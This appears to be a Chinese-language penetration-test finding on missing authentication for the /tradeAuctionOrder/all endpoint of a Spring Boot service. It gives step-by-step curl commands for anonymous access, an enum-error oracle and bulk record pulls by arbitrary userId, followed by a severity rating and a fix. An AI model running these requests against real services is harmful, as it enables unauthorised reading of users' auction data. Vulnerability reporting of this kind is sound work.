# nanac POST /tradeAuctionOrder/all 匿名可读（路由级鉴权缺失）

## 1. 前置条件
- 目标可达；**无需任何账号 / Cookie / Authorization 头**。
- 目标为 nanac 系自研 Spring Boot（`/nana/`、`/nana2/` 前端；同类接口多为整包 AES 响应，本接口是明文 JSON）。
- 只读，不改数据；POST 带 JSON body 时注意 `--http1.1`，部分 CDN 对 chunked 挑剔。

## 2. 三步定性

### 2.1 匿名访问即返回分页结构
```bash
curl -skS --http1.1 -A "$ARTEX_UA" \
  -H 'Content-Type: application/json' -X POST \
  --data '{}' \
  -D - https://<TARGET>/tradeAuctionOrder/all
```
判据：
- `HTTP/1.1 200`、`Content-Type: application/json`；
- **响应无 `X-Uid` 头**（该站登录态接口会回带 X-Uid）；
- body 含 `content` / `pageable` / `totalElements` / `empty`。

### 2.2 方法对照（确认不是网关泛化响应）
```bash
curl -skS -X GET https://<TARGET>/tradeAuctionOrder/all        # -> 500 Request method 'GET' not supported
curl -skS -X OPTIONS -D - -o /dev/null https://<TARGET>/tradeAuctionOrder/all   # -> 200, Allow: POST,OPTIONS
```
登录态接口（对照）/domainAsk/all、/mintOrder/all 无 token 时 → 401 + 845B 统一鉴权页；本接口 200 → 全局 401 过滤器未覆盖该路由。

### 2.3 枚举 oracle：证明进了真实业务方法
```bash
curl -skS --http1.1 -H 'Content-Type: application/json' -X POST \
  --data '{"query":{"status":"DEPOSIT"}}' https://<TARGET>/tradeAuctionOrder/all
```
回显：
```json
{"code":-1,"error":"The system is busy, please try again later.",
 "message":"No enum constant com.izouma.nineth.enums.AuctionOrderStatus.DEPOSIT"}
```
→ `query` 是固定 DTO（字段 `userId,status,type,hide,del,companyId`），不是通用 JPA Specification；
同时泄露内部枚举类名。合法值 `FINISH` 返回 200。

## 3. 数据面验证
```bash
curl -skS --http1.1 -A "$ARTEX_UA" -H 'Content-Type: application/json' -X POST \
  --data '{"query":{"userId":"38612815","status":"FINISH"},"page":0,"size":2000}' \
  https://<TARGET>/tradeAuctionOrder/all
```
- `query.userId` 可被匿名任意指定，`size` 可放大到 2000（服务端接受，不做登录态隔离）。
- 若 `totalElements > 0`，匿名即可读到全站拍卖单：归属用户、出价/成交价、`purchaserId` 等。
- 本目标实测 `totalElements = "0"`（拍卖订单表全局为空），影响未显现 → 定 **low**。

实测响应体样例（空表）：
```json
{"content":[],"pageable":{"sort":{"empty":true,"unsorted":true,"sorted":false},
 "offset":"0","pageNumber":0,"pageSize":100,"paged":true,"unpaged":false},
 "last":true,"totalElements":"0","totalPages":0,"number":0,"size":100,"first":true,"empty":true}
```

## 4. 失败时的常见原因
- **401 + 845B 统一鉴权页** → 接口已修/打到别的实例；不要为了绕过继续加 token 试，先换回 `{}` 复测。
- **500 `Request method 'GET' not supported`** → 正常，说明只吃 POST。
- **500 且 message 是枚举常量为空** → status 值不在枚举内，换 `FINISH` / `DEPOSIT,PURCHASE_PRICE`。
- **200 但 totalElements=0** → 表空 ≠ 未鉴权。判据是**有没有 401**，不是有没有数据；可拿 `{}` 与 `{"query":{...}}` 两次 200 作对照。
- **AES 密文响应** → 打到别的 nanac 实例的加密接口；本接口在原站为明文。

## 5. 影响与边界
- 缺陷本质是**接口级鉴权缺失**：单条路由未纳入全局 401 过滤器。
- 严重度取决于表内数据量；表空就只能定 low，不能吹成"泄露用户数据"。
- 若后续表内有数据，可直接按 `userId` 或省略过滤全量拉取（`size` 上限实测 ≥2000）。

## 6. 修复建议
把 `/tradeAuctionOrder/**` 纳入统一鉴权过滤器（与 `/mintOrder/all` 同级），
并在 service 层强制用当前登录 uid 覆盖 `query.userId`，禁止客户端指定。
